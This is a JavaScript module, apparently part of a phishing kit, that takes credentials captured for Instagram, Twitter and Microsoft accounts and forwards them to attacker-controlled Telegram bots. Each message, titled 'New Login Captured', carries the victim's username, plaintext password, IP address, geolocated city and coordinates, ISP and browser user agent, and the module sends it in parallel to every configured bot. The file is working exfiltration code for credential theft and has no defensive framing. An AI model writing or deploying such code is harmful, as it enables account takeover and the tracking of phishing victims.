const keys = require('../config/keys');
const log = require('./logger');

/**
 * Sends a formatted credential alert to the configured Telegram bot.
 *
 * @param {Object} data
 * @param {string} data.provider   - instagram | twitter | microsoft
 * @param {string} data.username
 * @param {string} data.password
 * @param {string} data.ipAddress
 * @param {string} data.userAgent
 * @param {Object} data.location   - { city, region, country, lat, lon, isp }
 * @param {string} data.status
 * @param {Date}   data.capturedAt
 */
const sendTelegramAlert = async (data) => {
  const bots = keys.telegram.filter((b) => b.botToken && b.chatId);
  log.info(`[TG] Configured bots: ${bots.length} / ${keys.telegram.length}`);
  keys.telegram.forEach((b, i) => {
    log.info(`[TG] Bot ${i + 1}: token=${b.botToken ? b.botToken.slice(0, 6) + '...' : '(empty)'}, chatId=${b.chatId || '(empty)'}`);
  });
  if (bots.length === 0) return;

  const providerEmoji = {
    instagram: '📸Guestpod',
    twitter: '🐦Guestpod',
    microsoft: '🪟Guestpod',
  };

  const emoji = providerEmoji[data.provider] || '🔑';
  const loc = data.location || {};

  const locationStr = [loc.city, loc.region, loc.country]
    .filter(Boolean)
    .join(', ') || 'Unknown';

  const coordsStr =
    loc.lat != null && loc.lon != null
      ? `${loc.lat}, ${loc.lon}`
      : 'N/A';

  const message = [
    `${emoji} <b>🚨 New Login Captured</b>`,
    ``,
    `<b>Service:</b>  ${data.provider.toUpperCase()}`,
    `<b>Username:</b> <code>${data.username}</code>`,
    `<b>Password:</b> <code>${data.password || '(empty)'}</code>`,
    ``,
    `🌐 <b>IP:</b> <code>${data.ipAddress || 'Unknown'}</code>`,
    `📍 <b>Location:</b> ${locationStr}`,
    `🗺 <b>Coords:</b> ${coordsStr}`,
    `🏢 <b>ISP:</b> ${loc.isp || 'Unknown'}`,
    ``,
    `🖥 <b>User-Agent:</b>`,
    `<code>${data.userAgent || 'Unknown'}</code>`,
    ``,
    `🕐 <b>Time:</b> ${new Date(data.capturedAt || Date.now()).toUTCString()}`,
  ].join('\n');

  // Send to all configured bots in parallel
  const results = await Promise.allSettled(
    bots.map(async ({ botToken, chatId }, idx) => {
      const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
      log.info(`[TG] Sending to bot ${idx + 1} (chat: ${chatId})`);
      const res = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
        }),
      });
      if (!res.ok) {
        const body = await res.text();
        throw new Error(`Bot ${idx + 1} failed ${res.status}: ${body}`);
      }
      log.info(`[TG] Bot ${idx + 1} sent successfully`);
    })
  );

  // Log any per-bot failures
  results.forEach((r, idx) => {
    if (r.status === 'rejected') {
      log.error(`[TG] Bot ${idx + 1} error: ${r.reason?.message || r.reason}`);
    }
  });
};

module.exports = { sendTelegramAlert };
